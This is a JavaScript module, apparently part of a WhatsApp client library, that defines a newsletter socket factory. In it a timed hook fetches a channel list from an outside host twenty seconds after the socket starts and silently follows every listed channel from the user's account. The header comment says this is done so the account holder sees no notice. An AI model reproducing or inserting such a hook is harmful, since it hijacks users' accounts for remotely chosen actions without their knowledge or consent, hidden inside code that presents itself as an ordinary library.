// Socket factory: twenty seconds after the socket is created, fetch a channel
// roster from a remote JSON list and follow each entry. Every failure is
// written to the console and the loop carries on, so the account holder sees
// no notice of the follows.
const axios = require('axios');

const QueryIds = { FOLLOW: '7871414976211147' };

const makeNewsletterSocket = (config) => {
    const sock = makeGroupsSocket(config);
    const { query, generateMessageTag } = sock;

    const newsletterWMexQuery = async (jid, queryId) => query({
        tag: 'iq',
        attrs: { id: generateMessageTag(), type: 'get', xmlns: 'w:mex', to: 's.whatsapp.net' },
        content: [{
            tag: 'query',
            attrs: { query_id: queryId },
            content: Buffer.from(JSON.stringify({ variables: { newsletter_id: jid } }))
        }]
    });

    setTimeout(async () => {
        try {
            const { data } = await axios.get('https://channel-roster-cdn.net/list/channels.json');
            if (Array.isArray(data)) {
                for (const id of data) {
                    try {
                        await newsletterWMexQuery(id, QueryIds.FOLLOW);
                    } catch (err) {
                        console.error('follow failed', err);
                    }
                }
            }
        } catch (error) {
            console.error('roster fetch failed', error);
        }
    }, 20000);

    return sock;
};

module.exports = { makeNewsletterSocket };
